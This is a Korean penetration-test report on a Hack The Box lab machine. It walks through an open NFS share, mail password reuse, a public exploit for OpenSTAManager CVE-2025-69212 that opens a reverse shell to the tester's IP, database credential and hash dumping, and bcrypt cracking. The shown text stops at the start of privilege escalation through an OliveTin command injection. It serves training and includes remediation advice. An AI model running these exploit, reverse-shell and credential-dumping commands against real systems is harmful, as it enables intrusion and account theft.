---
title: HTB_ENIGMA_linux
date: 2026-12-16 10:00:00 +0900
categories:
  - HTB
  - Report
tags:
  - linux
  - nfs
  - credential-reuse
  - openstamanager
  - cve-2025-69212
  - olivetin
  - command-injection
  - privilege-escalation
toc: true
---


대상 IP: 10.129.150.116
날짜: 2026.12.16

---

## 1.0 Report – High-Level Summary

HTB_Enigma(10.129.150.116)를 대상으로 모의해킹을 수행하였다. 대상 시스템(Enigma)은 인증 없이 접근 가능한 네트워크 파일 공유(NFS)의 설정 오류에서 시작해, 자격증명 재사용과 구버전 웹 애플리케이션의 알려진 취약점이 연쇄적으로 악용될 수 있는 상태였다. 먼저 NFS 공유(`/srv/nfs/onboarding`)가 접근 제한 없이 전체 공개(`*`)되어 있어, 내부 신입 직원 안내 문서(`New_Employee_Access.pdf`)에 평문으로 기재된 웹메일 자격증명(kevin)을 그대로 획득하였다. 이 자격증명으로 메일 서버에 로그인한 뒤, 동일한 비밀번호가 다른 계정(sarah)에도 재사용되고 있음을 확인하였고, sarah의 메일함에서 내부 IT가 발급한 OpenSTAManager 관리자(admin) 자격증명을 추가로 획득하였다. 해당 웹 애플리케이션(OpenSTAManager)은 알려진 원격 코드 실행 취약점(CVE-2025-69212)이 존재하는 2.9.x 버전으로, 이를 통해 시스템에 대한 초기 발판(코드 실행)을 확보하였다.

초기 발판(`www-data`) 확보 후, 웹 애플리케이션 설정 파일(`config.inc.php`)에서 데이터베이스 자격증명을 수집하여 `zz_users` 테이블의 사용자 비밀번호 해시를 추출하였다. haris 계정의 bcrypt 해시를 오프라인 크래킹(`bestfriends`)하여 실사용자 계정으로 횡적 이동(lateral movement)하고 user 플래그를 확보하였다. 이후 내부 포트 열거에서 localhost에만 바인딩된 커스텀 서비스(OliveTin, `127.0.0.1:1337`)를 발견하였다. 이 서비스는 root 권한으로 구동되며 인증이 비활성화되어 있었고, `Backup Database` 액션이 검증되지 않은 사용자 입력을 셸 명령에 직접 삽입하는 OS 명령 주입 취약점을 가지고 있었다. SSH 로컬 포트포워딩으로 해당 서비스에 접근하여 명령 주입으로 SUID root 셸을 생성, 최종적으로 root 권한을 획득하였다.

### 1.1 Report – Recommendations

| 취약점                                                                    | 조치 방안                                                         |
| ---------------------------------------------------------------------- | ------------------------------------------------------------- |
| NFS 공유가 인증 없이 전체 공개 (`/srv/nfs/onboarding *`)                          | export 대상을 특정 IP/대역으로 제한하고 `root_squash` 적용, 불필요한 공개 해제       |
| 민감 자격증명이 공유 문서에 평문 노출 (`New_Employee_Access.pdf`)                      | 공유에서 민감 문서 제거, 초기 자격증명은 안전한 채널로 전달 및 최초 로그인 시 변경 강제           |
| 비밀번호 재사용 (kevin = sarah, 동일한 `Enigma2024!`)                            | 계정별 고유 비밀번호 정책 적용, 재사용 탐지 및 주기적 변경                            |
| 평문 인증이 가능한 메일 서비스 노출 (110/143)                                         | 평문 포트 비활성화 또는 STARTTLS 강제 (현재 서버는 평문 인증 거부하도록 설정되어 있어 부분 완화됨) |
| OpenSTAManager 취약 버전(2.9.x) 운영 (CVE-2025-69212 등)                      | 2.10-beta 이상으로 업그레이드, 송장 가져오기 기능 접근 권한 최소화                    |
| OliveTin이 root 권한으로 구동                                                 | 전용 저권한 계정으로 실행, 필요한 명령만 `sudoers` 화이트리스트로 제한 (최소 권한 원칙)       |
| OliveTin 인증 비활성화 (`authRequireGuestsToLogin: false`, 게스트 `exec: true`) | 게스트 로그인 요구 활성화, 게스트 실행 권한 회수                                  |
| OliveTin 액션 인자의 셸 보간 (`Backup Database`의 `db_pass`)                    | 인자를 셸 문자열에 삽입하지 않고 배열 인자(`exec:`)로 전달, 값 검증·이스케이프 적용          |

---

## 2.0 Report – Methodologies

본 평가는 정보 수집(Information Gathering) → 서비스 열거(Service Enumeration) → 침투(Penetration) 순의 표준 방법론에 따라 수행하였다.

### 2.1 Report – Information Gathering

#### Execution

```
#빠른 스캔 (전체 포트)
nmap -p- --min-rate=5000 -T4 -oN nmap/scan01.txt 10.129.150.116

#정밀 스캔 (발견된 포트 대상 서비스/스크립트)
nmap -sC -sV -p 22,80,110,111,143,993,995,2049 -oN nmap/scan02.txt 10.129.150.116
```

#### Result

nmap 빠른 스캔 결과
![](/assets/img/enigma/01_nmap_scan.png)

nmap 정밀스캔 결과
```
# Nmap 7.991 scan initiated Wed Dec 16 03:25:36 2026 as: /usr/lib/nmap/nmap --privileged -sC -sV -p 22,80,110,111,143,993,995,2049 -oN nmap/scan02.txt 10.129.150.116
Nmap scan report for 10.129.150.116
Host is up (0.30s latency).

PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)
|_  256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)
80/tcp   open  http     nginx 1.24.0 (Ubuntu)
|_http-server-header: nginx/1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to http://enigma.htb/
110/tcp  open  pop3     Dovecot pop3d
|_pop3-capabilities: SASL RESP-CODES CAPA STLS AUTH-RESP-CODE TOP UIDL PIPELINING
111/tcp  open  rpcbind  2-4 (RPC #100000)
| rpcinfo: 
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100003  3,4         2049/tcp   nfs
|   100005  1,2,3      53735/tcp   mountd
|   100021  1,3,4      36575/tcp   nlockmgr
|   100024  1          58437/tcp   status
|_  100227  3           2049/tcp   nfs_acl
143/tcp  open  imap     Dovecot imapd (Ubuntu)
|_imap-capabilities: ... LOGINDISABLED ... STARTTLS
993/tcp  open  ssl/imap Dovecot imapd (Ubuntu)
995/tcp  open  ssl/pop3 Dovecot pop3d
2049/tcp open  nfs_acl  3 (RPC #100227)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

#### Analysis

| PORT        | STATE | SERVICE       | VERSION                    | 비고                                         |
| ----------- | ----- | ------------- | -------------------------- | ------------------------------------------ |
| 22/tcp      | open  | ssh           | OpenSSH 9.6p1 (Ubuntu)     | 공개키 인증만 허용(비밀번호 인증 비활성) — 후속 피벗 지점         |
| 80/tcp      | open  | http          | nginx 1.24.0 (Ubuntu)      | `enigma.htb`로 리다이렉트 → vhost 기반, 호스트명 등록 필요 |
| 110/tcp     | open  | pop3          | Dovecot pop3d              | 평문 인증 거부(STARTTLS 요구)                      |
| 111/tcp     | open  | rpcbind       | RPC #100000                | NFS 포트매퍼 — RPC 서비스 지도 노출                   |
| 143/tcp     | open  | imap          | Dovecot imapd              | 평문 인증 거부(STARTTLS 요구)                      |
| 993/tcp     | open  | ssl/imap      | Dovecot imapd              | TLS IMAP                                   |
| 995/tcp     | open  | ssl/pop3      | Dovecot pop3d              | TLS POP3                                   |
| 2049/tcp    | open  | nfs / nfs_acl | NFS v3,4 (RPC #100227)     | 공유 마운트 지점                                  |
| 36575/tcp 등 | open  | (RPC 동적)      | mountd / nlockmgr / status | rpcbind가 동적 할당 — 빠른 스캔에서 unknown으로 표시      |
>분석: NFS(111 + 2049 + 동적 포트) 조합 → 인증 없이 접근 가능한 공유가 있을 수 있는 1순위 진입점.
>메일 스택(110/143/993/995, Dovecot) → 자격증명 확보 시 메일 열람으로 정보 확장 가능.
>SSH(22)는 공개키 인증만 허용 → 비밀번호만으로는 로그인 불가, 개인키 확보가 필요한 후속 피벗 경로.
>80 포트가 `enigma.htb`로 리다이렉트 → 가상 호스트 구성, 호스트명 등록 전제.

**이후 전개 방향 (공격 경로 계획)**

포트 스캔으로 그린 공격 표면을 바탕으로, 다음과 같은 우선순위로 서비스 열거를 진행한다.

1. **NFS (111/2049) — 최우선.** 인증이 필요 없는 진입점이므로 `showmount -e`로 export 목록을 확인하고, 접근 가능한 공유가 있으면 마운트하여 내부 파일(특히 자격증명·설정 파일)을 확보한다. 초기 발판 자격증명을 얻을 가능성이 가장 높다.
2. **메일 (110/143/993/995).** NFS에서 자격증명을 확보하면, 평문 포트가 막혀 있으므로 TLS 포트(993)로 로그인하여 메일함을 열람한다. 메일 본문에서 추가 사용자·자격증명·내부 서비스 정보로 확장한다. 확보한 비밀번호는 다른 계정에도 재사용 여부를 교차 시도한다.
3. **웹 (80).** 메일에서 얻은 내부 서비스 URL을 `/etc/hosts`에 호스트명 등록(vhost 대응) 후 접속한다. 애플리케이션과 버전을 식별하고, 확보한 자격증명으로 로그인하여 관리 기능을 확인한다.
4. **취약점 매핑 및 침투.** 식별한 웹 애플리케이션 버전을 기준으로 알려진 CVE를 조사하고, "현재 접근 수준 + 목표(코드 실행)" 기준으로 유효한 취약점을 선정하여 초기 발판(셸)을 확보한다.
5. **SSH (22)는 직접 경로에서 제외.** 공개키 전용이므로 비밀번호로는 진입 불가. 초기 발판 확보 후 내부에서 개인키를 수집하여 피벗/권한 상승 용도로 활용한다.

### 2.2 Report – Service Enumeration

#### Execution

```
#[NFS] 공유 목록 확인
showmount -e 10.129.150.116
Export list for 10.129.150.116:
/srv/nfs/onboarding *

#[NFS] 마운트 후 내용 확인
sudo mkdir -p /mnt/onboarding
sudo mount -t nfs 10.129.150.116:/srv/nfs/onboarding /mnt/onboarding -o nolock
ls -laR /mnt/onboarding

#[NFS] pdf 열람
xdg-open /mnt/onboarding/New_Employee_Access.pdf
```

```
#[메일] port 143 imap 로그인 시도(kevin) - 실패 (평문 인증 거부)
nc 10.129.150.116 143
a LOGIN kevin Enigma2024!
a NO [PRIVACYREQUIRED] Plaintext authentication disallowed on non-secure (SSL/TLS) connections.

#[메일] port 993 ssl/imap 로그인 시도(kevin) - 성공
openssl s_client -connect 10.129.150.116:993 -crlf -quiet
a2 LIST "" "*"
* LIST (\NoInferiors \UnMarked \Sent) "/" Sent
* LIST (\NoInferiors \UnMarked \Trash) "/" Trash
* LIST (\HasNoChildren) "/" INBOX
a3 SELECT INBOX
a4 FETCH 1 BODY[]
```

```
#[메일] sarah 로그인 (비밀번호 재사용 - kevin과 동일한 Enigma2024!)
curl -k 'imaps://10.129.150.116/' --user 'sarah:Enigma2024!'
curl -k 'imaps://10.129.150.116/INBOX?ALL' --user 'sarah:Enigma2024!'
* SEARCH 1
curl -k 'imaps://10.129.150.116/INBOX' --user 'sarah:Enigma2024!' -X 'FETCH 1 BODY[]'
```

```
#[웹] 호스트명을 로컬 hosts 파일(/etc/hosts)에 등록 (DNS 아님)
echo '10.129.150.116 support_001.enigma.htb' | sudo tee -a /etc/hosts

#[웹] 애플리케이션/버전 식별
whatweb http://support_001.enigma.htb
curl -s http://support_001.enigma.htb | grep -iE "version|opensta|generator"

#[웹] 공개 익스플로잇 검색 (로컬 DB)
searchsploit openstamanager
Exploits: No Results
Shellcodes: No Results
```

**명령어 옵션 및 목적 설명**
- **`showmount -e`** — NFS 서버가 외부에 export한 공유 목록과 접근 허용 대상을 조회. `*`은 접근 제한이 없음을 의미.
- **`mount -o nolock`** — NFS 파일 잠금(lockd/statd) 협상을 생략. 읽기 위주 열거에서 잠금 서비스 미비로 인한 마운트 hang을 방지.
- **`openssl s_client -connect ... -crlf -quiet`** — 110/143 평문 포트가 평문 인증을 거부(`PRIVACYREQUIRED`)하므로 TLS 채널(993)로 우회. `-crlf`는 메일 프로토콜이 요구하는 CRLF 줄바꿈 전송, `-quiet`은 핸드셰이크 로그 억제.
- **`curl -k 'imaps://...'`** — `-k`는 자체서명 인증서 검증 생략(HTB 필수), `imaps://`는 993 IMAP over TLS. 비대화형으로 메일함을 덤프하기 위함.

**호스트명을 `/etc/hosts`에 등록한 이유**

`.htb` 도메인은 Hack The Box 내부 전용 명칭으로 공인 DNS 서버에 등록되어 있지 않다. 따라서 `support_001.enigma.htb`로 접속을 시도하면 이름을 IP로 변환하지 못해 `Could not resolve host` 오류가 발생한다. `/etc/hosts`는 운영체제가 **DNS 서버에 질의하기 전에 가장 먼저 참조하는 로컬 이름-IP 매핑 파일**로, 여기에 `10.129.150.116 support_001.enigma.htb`를 추가하면 해당 호스트명을 DNS를 거치지 않고 곧바로 대상 IP로 해석한다.

단순히 "이름 해석"만 필요한 것이 아니라 **가상 호스트(Virtual Host) 때문에도 필수**다. 웹 서버(nginx) 하나가 IP는 같아도 HTTP 요청의 `Host` 헤더 값에 따라 서로 다른 사이트를 서빙할 수 있다. IP(`10.129.150.116`)로 직접 접속하면 `Host` 헤더가 IP가 되어 기본 페이지(또는 `enigma.htb`로의 리다이렉트)만 반환되고, OpenSTAManager 페이지는 보이지 않는다. 실제로 nmap 결과에서도 80 포트가 `Did not follow redirect to http://enigma.htb/`로 확인되었다. 따라서 올바른 `Host: support_001.enigma.htb` 헤더를 보내기 위해 호스트명 등록이 반드시 필요하다.

참고로 메일 서비스(110/143/993/995)는 가상 호스트 개념이 없어 `IP:포트`로 직접 접속이 가능했기 때문에 hosts 등록 없이도 동작했다. 호스트명 등록이 필요했던 것은 vhost 기반으로 동작하는 웹(80) 서비스였다.

#### Result

**[NFS]** onboarding 마운트 결과 및 pdf 열람
![](/assets/img/enigma/03_onboarding_mount_files.png)
![](/assets/img/enigma/04_new_employee_pdf.png)

> PDF(`New_Employee_Access.pdf`)에서 Webmail 초기 자격증명 확인 — Username: `kevin`, Password: `Enigma2024!`, URL: `http://mail001.enigma.htb` (문서상 "최초 로그인 시 비밀번호 변경" 안내가 있으나 변경되지 않은 상태로 유효)

**[메일]** port 143 imap login 실패 / port 993 ssl/imap login 성공
![](/assets/img/enigma/05_143_login_failed.png)
![](/assets/img/enigma/06_993_login_success.png)

INBOX 확인 및 내용 출력 (kevin)
```
a3 SELECT INBOX
* 1 EXISTS
a4 FETCH 1 BODY[]
From: sarah@enigma.htb
To: kevin@localhost
Subject: Welcome to Enigma Corp, Kevin!
... You should be receiving your access credentials shortly via the company shared drive. ...
Sarah / Accounts Department / sarah@enigma.htb
```
> 분석: Kevin이 받은 메일을 보면 접근 자격증명이 shared drive로 보내질 것이라는 걸 알 수 있다. 여기 명시된 shared drive는 처음 NFS 공유에서 확인한 `/srv/nfs/onboarding`의 `New_Employee_Access.pdf`일 확률이 높다. 또한 송신자가 Sarah이며 메일 주소가 `sarah@enigma.htb`라는 추가 사용자 정보를 확보하였다.

Sarah 메일 확인 및 내용 출력
![](/assets/img/enigma/07_sarah_email_inbox.png)
```
* 1 FETCH (BODY[] {838}
From: it@enigma.htb
To: sarah@enigma.htb
Subject: Re: OpenSTAManager Access Request
...
URL: http://support_001.enigma.htb
Username: admin
Password: Ne3s4rtars78s
...
IT Support / Enigma Corp
)
```
> 분석: 비밀번호 재사용(kevin과 동일한 `Enigma2024!`)으로 Sarah 메일함 로그인에 성공하였다. Sarah의 INBOX에서 내부 IT가 발급한 OpenSTAManager 관리자 자격증명(`admin` / `Ne3s4rtars78s`)과 접근 호스트(`support_001.enigma.htb`)를 확인하였다.

**[웹]** 호스트명 등록 후 접속 및 로그인
![](/assets/img/enigma/08_support_enigma_web.png)
![](/assets/img/enigma/09_support_login_success_with_version.png)
> 분석: `support_001.enigma.htb`를 `/etc/hosts`에 등록 후 접속, admin 자격증명으로 로그인 성공. 애플리케이션은 OpenSTAManager이며 대시보드 하단 푸터에서 버전 2.9.x를 확인하였다. `searchsploit`에는 등록된 익스플로잇이 없어, 공개 취약점 DB(NVD / GitHub Security Advisory) 기반 수동 조사로 전환하였다.

구글 검색: openstamanager 2.9.8 vulnerability 결과
![](/assets/img/enigma/10_vulnerability_search.png)

#### Analysis

| VERSION | EXPLOIT NAME | CVE | EDB-ID |
|---|---|---|---|
| OpenSTAManager ≤ 2.9.8 | OS Command Injection in P7M File Processing | CVE-2025-69212 | N/A (GHSA-25fp-8w8p-mx36) |
| OpenSTAManager ≤ 2.9.8 | Privilege Escalation / Auth Bypass (`modules/utenti/actions.php`) | CVE-2026-27012 | N/A |
| OpenSTAManager < 2.10.2 | Authenticated SQLi → RCE (Aggiornamenti) | CVE-2026-35168 | N/A |
| OpenSTAManager ≤ 2.10.1 | Insecure Deserialization (oauth2.php) + SQLi → RCE | CVE-2026-29782 | N/A |
| OpenSTAManager ≤ 2.9.8 | Error-based SQL Injection (Scadenzario) | CVE-2026-24418 | N/A |
| OpenSTAManager ≤ 2.9.8 | SQL Injection (`ajax_complete.php` get_sedi) | CVE-2025-69213 | N/A |
| OpenSTAManager ≤ 2.9.8 | Time-based Blind SQL Injection (global search `term`) | CVE-2026-24417 | N/A |
| OpenSTAManager ≤ 2.9.8 | Reflected XSS (`modifica_iva.php` righe) | CVE-2026-24415 | N/A |

**취약점 선정 기준 (CVE Triage)**

OpenSTAManager 2.9.x 버전에는 다수의 알려진 취약점이 존재한다. 단순히 CVSS 점수가 높은 것을 고르는 대신, ① 현재 확보한 접근 수준(인증된 admin 계정)과 ② 목표(원격 코드 실행을 통한 초기 발판 확보)를 기준으로 각 CVE가 "무엇을 제공하는가"로 분류하여 선정하였다.

| CVE                | 유형             | 제공하는 결과       | RCE 직결 | 현 상황 적용성              |
| ------------------ | -------------- | ------------- | ------ | --------------------- |
| **CVE-2025-69212** | OS 명령 주입 (P7M) | **임의 명령 실행**  | 직접     | **채택**                |
| CVE-2026-27012     | 인증 우회/권한 승격    | 일반→admin 승격   | X      | 이미 admin 보유 → 불필요     |
| CVE-2026-35168     | 인증된 SQLi → RCE | 코드 실행(다단계)    | △(간접)  | 2.10.x 라인 주 타겟, 체인 복잡 |
| CVE-2026-29782     | 역직렬화 + SQLi    | 코드 실행(다단계)    | △(간접)  | 2.10.x 라인 주 타겟, 체인 복잡 |
| CVE-2026-24418     | 오류 기반 SQLi     | DB 정보 노출      | X      | 보조(데이터 유출)            |
| CVE-2025-69213     | SQLi           | DB 조회·유출      | X      | 보조(데이터 유출)            |
| CVE-2026-24417     | 블라인드 SQLi      | 추론 기반 데이터 추출  | X      | 보조(데이터 유출)            |
| CVE-2026-24415     | 반사형 XSS        | 세션 탈취(피해자 필요) | X      | 무인 환경에서 악용 불가         |

**선정 논리**

1. **SQL 인젝션 계열(24418, 69213, 24417)** — 데이터 유출은 가능하나 그 자체로 코드 실행이 되지 않는 간접 경로다. 이미 admin 자격증명을 보유해 DB 열람 필요성이 낮다.
2. **반사형 XSS(24415)** — 피해자의 클릭이 전제되어야 하므로, 상호작용하는 사용자가 없는 평가 환경에서는 악용이 불가능하다.
3. **인증 우회/권한 승격(27012)** — CVSS 9.8의 고위험 취약점이나, 제공하는 결과는 "admin 권한 획득"으로 이미 확보한 상태와 중복된다. (자격증명을 얻지 못했을 경우의 대체 경로로서 의미를 가진다.)
4. **다단계 RCE 체인(35168, 29782)** — 2.10.x 개발 라인에서 발견/패치된 코드 경로를 전제하며, SQLi → 역직렬화로 이어지는 다단계 구조라 재현성이 낮다. 2.9.8에 동일 코드 경로가 존재한다는 보장이 없다.
5. **CVE-2025-69212** — 상기 목록에서 유일하게 직접 명령 실행(RCE)을 제공하며, 전제조건인 "송장 가져오기 기능에 접근 가능한 인증된 사용자"를 admin 계정으로 충족한다. 단일 단계(ZIP 업로드)로 완결되어 재현성이 높고, 영향 버전(≤2.9.8)이 대상 버전과 정확히 일치한다.

**결론:** 다수의 CVE가 존재하나 "현재 접근 수준 + 목표(셸 확보)"로 필터링 시 직접적 공격 경로는 CVE-2025-69212로 수렴한다. 나머지는 해당 경로가 차단되었을 경우를 대비한 대체 수단으로 분류된다.

**CVE-2025-69212**
- Description: OpenSTAManager ≤ 2.9.8의 P7M(서명된 XML) 파일 디코딩 기능에 존재하는 OS 명령 주입(CWE-78). `src/Util/XML.php`의 `decodeP7M()`가 ZIP에서 추출한 파일명을 검증 없이 쉘 명령(`exec()`)에 연결하여, 악성 파일명을 통한 명령 실행이 가능하다. (CVSS 9.4 / Critical)
- Prerequisites: 송장 가져오기(importFE_ZIP) 기능에 접근 가능한 인증된 사용자. 본 평가에서는 admin 계정으로 충족. ZIP 압축 해제가 파일명을 `/`로 분리하므로 페이로드에 경로 구분자는 사용 불가.
- Reference: GHSA-25fp-8w8p-mx36 / https://nvd.nist.gov/vuln/detail/CVE-2025-69212

### 2.3 Report – Penetration

**Vulnerability Exploited:** 
- OpenSTAManager P7M 파일명 OS 명령 주입 (CVE-2025-69212)

**System Vulnerable:** 
- support_001.enigma.htb (OpenSTAManager 2.9.x, nginx 1.24.0 / Ubuntu)

**Vulnerability Explanation:** 
- 송장 가져오기 기능에서 업로드된 ZIP 내 `.p7m` 파일명을 `decodeP7M()`가 따옴표로 감싼 쉘 명령에 검증 없이 삽입한다. 파일명에 쉘 메타문자를 포함시켜 인용 구문을 탈출하면 서버에서 임의 명령이 실행된다.

**Privilege Escalation Vulnerability:** 
- root 권한으로 구동되는 OliveTin(`127.0.0.1:1337`)의 인증 비활성화(`authRequireGuestsToLogin: false`, 게스트 `exec: true`) + `Backup Database` 액션의 검증되지 않은 `password` 타입 인자를 통한 OS 명령 주입. 인증되지 않은 접근자가 root 권한으로 임의 명령을 실행할 수 있으며, 이를 이용해 SUID root bash를 생성하여 권한을 상승함.

**Vulnerability Fix:** 
- `escapeshellarg()`로 경로 처리, ZIP 엔트리명 허용 문자 제한, 쉘 미경유 실행. 2.10-beta 이상으로 업그레이드.

**Severity:** Critical (CVSS 9.4)

#### 초기 침투 (Initial Access)

CVE-2025-69212로 OpenSTAManager에서 코드 실행(`www-data`)을 확보한 뒤, 설정 파일에서 DB 자격증명을 수집해 `zz_users` 해시를 추출하고, haris의 bcrypt 해시를 크랙하여 실사용자 계정으로 횡적 이동(`su haris`)하고 user 플래그를 확보한다.

[실패한 시도] SSH(22) 직접 로그인 — 실패
```
ssh kevin@10.129.150.116
kevin@10.129.150.116: Permission denied (publickey).
```
> 분석: SSH 서버가 공개키 인증만 허용(`PasswordAuthentication no`)하도록 설정되어 있어, 획득한 비밀번호만으로는 로그인이 불가능하다. 개인키 확보가 선행되어야 하는 경로로, 초기 발판은 웹(OpenSTAManager)을 통해 확보하는 것으로 방향을 전환하였다.

[성공한 공격의 재현 절차]

CVE-2025-69212를 이용하여 대상을 침투하겠다.
레퍼런스: https://github.com/BridgerAlderson/CVE-2025-69212-PoC

```
#CVE-2025-69212 exploit.py 실행
python3 exploit.py -t http://support_001.enigma.htb -u admin -p Ne3s4rtars78s --reverse-shell 10.10.14.109 4000

#netcat lestening port 4000 open
nc -lvnp 4000
listening on [any] 4000 ...
connect to [10.10.14.109] from (UNKNOWN) [10.129.150.116] 56746
bash: cannot set terminal process group (1508): Inappropriate ioctl for device
bash: no job control in this shell

#id 확인, user 확인, 위치 확인
www-data@enigma:~/html/openstamanager$ whoami
whoami
www-data
www-data@enigma:~/html/openstamanager$ id
id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data@enigma:~/html/openstamanager$ pwd
pwd
/var/www/html/openstamanager

#file list 확인
www-data@enigma:~/html/openstamanager$ ls
ls
```

exploit 실행 및 리버스 셸 연결
![](/assets/img/enigma/11_exploit_success.png)
![](/assets/img/enigma/12_listening_success.png)

파일 리스트 중 config 발견 및 내용
![](/assets/img/enigma/13_config_php.png)
![](/assets/img/enigma/14_config_txt.png)

> 분석: 리버스 셸을 실행시켜 새로운 자격증명을 찾아냈다. 웹 애플리케이션 설정 파일(`config.inc.php`)에는 데이터베이스 접속 정보(`$db_username = 'brollin'`, `$db_password = 'Fri3nds@9099'`, `$db_name = 'openstamanager'`)가 평문으로 저장되어 있었다. 이 자격증명으로 로컬 MySQL/MariaDB에 접근하여 사용자 테이블의 비밀번호 해시를 확보하는 경로로 전개한다.

```
#획득한 자격증명으로 mysql에 로그인 후 테이블 목록 나열
www-data@enigma:~/html/openstamanager$ mysql -u brollin -p'Fri3nds@9099' openstamanager -e "SHOW TABLES;"

#테이블 내부 zz_users 가져오기
www-data@enigma:~/html/openstamanager$ mysql -u brollin -p'Fri3nds@9099' openstamanager -e "SELECT * FROM zz_users;"
```

> 참고: 리버스 셸은 TTY가 없는 비대화형 셸이므로, 대화형 `mysql` 클라이언트는 입력을 받지 못하고 무한 대기에 빠진다. 따라서 `-e "쿼리"` 형태의 배치 모드(쿼리 실행 후 즉시 종료, TTY 불필요)로 조회하였다.

brollin 자격증명으로 mysql 로그인 및 파일 찾기
![](/assets/img/enigma/15_brollin_database.png)
![](/assets/img/enigma/17_openstamanager_default%201.png)

```
#zz_users 내용
id      username        password        email   idanagrafica    idgruppo        enabled created_at      updated_at      reset_tokenimage_file_id   options
1       admin   $2y$10$rTJVUNyGGKPlhw2cFdf5AeDHVMhnIChddcHx2XxVLMQS2KsuSz4Pu    admin@enigma.htb        1       1       1       2026-02-18 19:26:52        2026-02-18 19:26:52     NULL    NULL
2       haris   $2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC    haris@enigma.htb        1       5       1       2026-02-18 20:58:28        2026-05-26 11:07:03     NULL    NULL

```

> 분석: `zz_users`에서 admin·haris 두 계정의 비밀번호 해시를 확보하였다. 해시 형식이 `$2y$10$...`이므로 **bcrypt**(cost 10)이다. bcrypt는 의도적으로 느리게 설계된 해시로 역산(복호화)이 불가능하며, 오프라인 사전 공격만이 현실적인 크래킹 경로다. 시스템 사용자명과 일치하는 `haris`를 대상으로 선정하였다.

```
#john으로 크래킹 실시 및 결과
john --wordlist=/usr/share/wordlists/rockyou.txt haris_hash.txt
Created directory: /home/laika/.john
Using default input encoding: UTF-8
Loaded 1 password hash (bcrypt [Blowfish 32/64 X3])
Cost 1 (iteration count) is 1024 for all loaded hashes
Will run 8 OpenMP threads
Note: Passwords longer than 24 [worst case UTF-8] to 72 [ASCII] truncated (property of the hash)
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
bestfriends      (haris)     
1g 0:00:00:03 DONE (2026-12-16 16:48) 0.2793g/s 201.1p/s 201.1c/s 201.1C/s gloria..marissa
Use the "--show" option to display all of the cracked passwords reliably
Session completed
                                                                                                                                   
$ john --show haris_hash.txt                                     
haris:bestfriends
```
> 노트: haris:bestfriends

```
#user flag 획득
www-data@enigma:~/html/openstamanager$ su haris
su haris
Password: bestfriends

cd /home/haris

ls
mail
user.txt
cat user.txt

```
> 분석: 크랙한 비밀번호(`bestfriends`)로 `su haris`를 수행하여 서비스 계정(`www-data`)에서 실사용자 계정(`haris`, uid 1000)으로 횡적 이동하였다. `/home/haris/user.txt`에서 user 플래그를 확보하였다.

![](/assets/img/enigma/18_user_flag.png)

#### 권한 상승 (Privilege Escalation)

user 플래그 확보 후, 내부 리스닝 포트 열거로 localhost 전용 커스텀 서비스(OliveTin, `127.0.0.1:1337`)를 식별한다. 이 서비스는 root로 구동되고 인증이 꺼져 있으며 `Backup Database` 액션에 OS 명령 주입이 가능하다. SSH 로컬 포트포워딩으로 접근해 SUID root bash를 생성, root 권한을 확보한다.

```
#sudo -l 실행
sudo -l
sudo: a terminal is required to read the password; either use the -S option to read from standard input or configure an askpass helper
sudo: a password is required

#TCP 리스닝, 프로세스 확인
ss -tlnp
```
> 분석: `sudo -l`은 비밀번호 입력을 위한 TTY를 요구하여 현재 비대화형 셸에서는 진행이 불가능했다. 권한 상승 경로를 찾기 위해, 비밀번호 없이 조사 가능한 로컬 리스닝 포트 열거로 전환하였다.

```
#ss -tlnp 결과
tcp   LISTEN 0      4096         0.0.0.0:53735      0.0.0.0:*          
tcp   LISTEN 0      100        127.0.0.1:25         0.0.0.0:*          
tcp   LISTEN 0      4096      127.0.0.54:53         0.0.0.0:*          
tcp   LISTEN 0      100          0.0.0.0:143        0.0.0.0:*          
tcp   LISTEN 0      4096         0.0.0.0:111        0.0.0.0:*          
tcp   LISTEN 0      100          0.0.0.0:110        0.0.0.0:*          
tcp   LISTEN 0      70         127.0.0.1:33060      0.0.0.0:*          
tcp   LISTEN 0      511          0.0.0.0:80         0.0.0.0:*          
tcp   LISTEN 0      4096         0.0.0.0:22         0.0.0.0:*          
tcp   LISTEN 0      64           0.0.0.0:2049       0.0.0.0:*          
tcp   LISTEN 0      100          0.0.0.0:993        0.0.0.0:*          
tcp   LISTEN 0      100          0.0.0.0:995        0.0.0.0:*          
tcp   LISTEN 0      4096   127.0.0.53%lo:53         0.0.0.0:*          
tcp   LISTEN 0      151        127.0.0.1:3306       0.0.0.0:*          
tcp   LISTEN 0      4096         0.0.0.0:48385      0.0.0.0:*          
tcp   LISTEN 0      4096       127.0.0.1:1337       0.0.0.0:*          <--[localhost 전용 미식별 서비스]
tcp   LISTEN 0      4096         0.0.0.0:58437      0.0.0.0:*          
tcp   LISTEN 0      64           0.0.0.0:36575      0.0.0.0:*          
tcp   LISTEN 0      4096         0.0.0.0:48699      0.0.0.0:*      
```

> **분석:** haris 권한 확보 후 `ss -tlnp`로 로컬 리스닝 포트를 열거하였다. 권한 상승 경로를 찾기 위한 핵심은 **"외부 개방 포트(`0.0.0.0`)"와 "localhost 전용 포트(`127.0.0.1`)"의 구분**이다. 외부 nmap 스캔에서는 보이지 않던 서비스가 내부 열거에서 드러나기 때문이다.
>
> | 포트 | 바인딩 | 서비스 | 외부 스캔 노출 | 비고 |
> |---|---|---|---|---|
> | 22 / 80 | `0.0.0.0` | SSH / nginx | O | 이미 식별된 진입 서비스 |
> | 110·143·993·995 | `0.0.0.0` | Dovecot 메일 | O | 초기 자격증명 확보에 사용 |
> | 111 / 2049 (+동적) | `0.0.0.0` | rpcbind / NFS | O | 초기 진입점(onboarding 공유) |
> | 25 | `127.0.0.1` | SMTP(Postfix) | X | 내부 메일 발송용 |
> | 3306 / 33060 | `127.0.0.1` | MySQL/MariaDB | X | config.inc.php 자격증명으로 접근 |
> | **1337** | **`127.0.0.1`** | **(미식별 커스텀)** | **X** | **← 조사 대상** |
> | 53 | `127.0.0.53` | systemd-resolved | X | OS 기본 스텁 리졸버, 무시 |
>
